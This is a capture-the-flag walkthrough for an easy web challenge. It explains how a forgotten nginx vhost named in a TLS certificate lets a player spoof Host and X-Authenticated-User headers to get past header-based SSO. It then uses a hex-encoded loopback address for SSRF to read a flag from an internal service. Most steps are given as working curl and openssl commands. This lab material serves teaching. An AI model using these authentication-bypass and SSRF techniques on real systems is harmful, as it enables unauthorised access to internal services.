# Walkthrough — reading-room (web / easy)

## Topology

```
players ──HTTP/HTTPS──> nginx (edge, the ONLY exposed ports 80/443)
                          │  vhost "_"               -> strips X-Authenticated-User (client claims
                          │                            never reach the backend)
                          │  vhost "sibilla.internal" -> leftover from acceptance tests: forwards
                          │                            the request as-is, so a client-supplied
                          │                            identity assertion passes through untouched
                          │  BOTH vhosts include the same filters on the raw query string:
                          │  internal-address deny-list + blanket percent-encoding refusal
                          ▼
                        Apache (php:8.3-apache, 127.0.0.1:8080, never exposed)
                          ├─ /              WPA public site (decoy)
                          ├─ /preview/      URL fetcher behind header-SSO: requires the gateway-asserted
                          │                 identity X-Authenticated-User: probe-operator (the vuln is
                          │                 the off-gateway route, not the gate itself)
                          └─ 127.0.0.1:8081 internal service, loopback-only, UNauthenticated,
                                            directory listing ON, holds flag.txt
```

## The "leftover" vhost

This edge config was a test box before it was production: the vendor ran
acceptance tests against the full path (edge → Apache → header-SSO) using the
internal name `sibilla.internal`, and to do that added a small extra vhost
for that name plus a self-signed cert. At go-live the public vhost was added
(the correct one, which blanks `X-Authenticated-User` on every request but
authenticates nothing itself) and the test stuff was never removed from the
server:
`front/conf.d/20-internal-vhost.conf` was never deleted, and nginx keeps
activating every block it finds. So the door built for the testers
still works; it just answers only the client that writes
`Host: sibilla.internal`, a name no link or page publishes anymore, but one
the forgotten test certificate still broadcasts to anyone who connects to
:443.

## Solution

### Step 1 — Read the shipped source and just try the probe

```bash
curl -i 'http://TARGET/preview/'
```

The response code is 403. So the player tries it with the exact credential
documented at `src/conf/10-portal-public.conf:19`:

```bash
curl -i -H 'X-Authenticated-User: probe-operator' 'http://TARGET/preview/'
```

Still 403.

This is the key deduction of the challenge. The backend gate
compares the header against a fixed string (`src/conf/10-portal-public.conf:19`
shows the `Require expr` verbatim) and with a correct claim it should have
answered. A correct claim that is still rejected means the claim never
arrived, therefore something on the path deletes it. On
the public route, that something is the edge vhost: it clears the identity
header on every request, but it performs no authentication of its own. The
403 is therefore a routing problem, not a permissions problem. There must
be another path to the same backend that does not scrub headers. nginx picks
a vhost by `Host:`, so the question becomes: what other `server_name` exists
on this box?

### Step 2 — The TLS certificate leaks the vhost name

Since the Agency's services answer over TLS, the one place an nginx `server_name`
becomes public is in the certificate.

```bash
openssl s_client -connect TARGET:443 </dev/null 2>/dev/null \
  | openssl x509 -noout -subject -ext subjectAltName
# CN / SAN: sibilla.internal, www.sibilla.internal
```

Certificates are handed out in the clear before any request is
sent, and internal-facing names frequently end up in them. Here, a self-signed
cert made for the acceptance-test hostname is reused as the default cert.

### Step 3 — Spoof the Host and become the gateway

```bash
curl -i -H 'Host: sibilla.internal' 'http://TARGET/preview/'
# 403 — wrong door? no: this time the claim is simply absent
curl -i -H 'Host: sibilla.internal' -H 'X-Authenticated-User: probe-operator' \
  'http://TARGET/preview/'
# 200 — the Service Status Probe usage page
```

Nginx routes on the client-supplied `Host:` header, so writing the leaked name into
the header lands in the leftover vhost. That vhost was copied from the acceptance-test
config and proxies `location /` to the same Apache without the edge's
`proxy_set_header X-Authenticated-User ""`. The backend's header-SSO was built
on one assumption: only the gateway can set this header. The Directorate
retired that gateway, and nothing legitimately sets the header anymore. The
assumption is now false, so the client asserts its own identity.

### Step 4 — Meet the deny-list

Now the SSRF itself. Try the obvious thing first:

```bash
curl -H 'Host: sibilla.internal' -H 'X-Authenticated-User: probe-operator' \
  'http://TARGET/preview/?pt=http://127.0.0.1:8081/'
# 404
```

A 404, but the probe itself never answers 404 (it does 400 and 502), so this
refusal happened at the edge, before the request was ever forwarded.

The player has no visibility on filter's rules so this means doing some tries.

The solution is to write `127.0.0.1` in hexadecimal, ie. `0x7f000001`:

```bash
curl -s -H 'Host: sibilla.internal' -H 'X-Authenticated-User: probe-operator' \
  'http://TARGET/preview/?pt=http://0x7f000001:8081/'
# 200 — the internal service's directory listing, flag.txt in plain sight
```

At the end, the request to obtain the flag is:

```bash
curl -s -H 'Host: sibilla.internal' -H 'X-Authenticated-User: probe-operator' \
  'http://TARGET/preview/?pt=http://0x7f000001:8081/flag.txt'
```
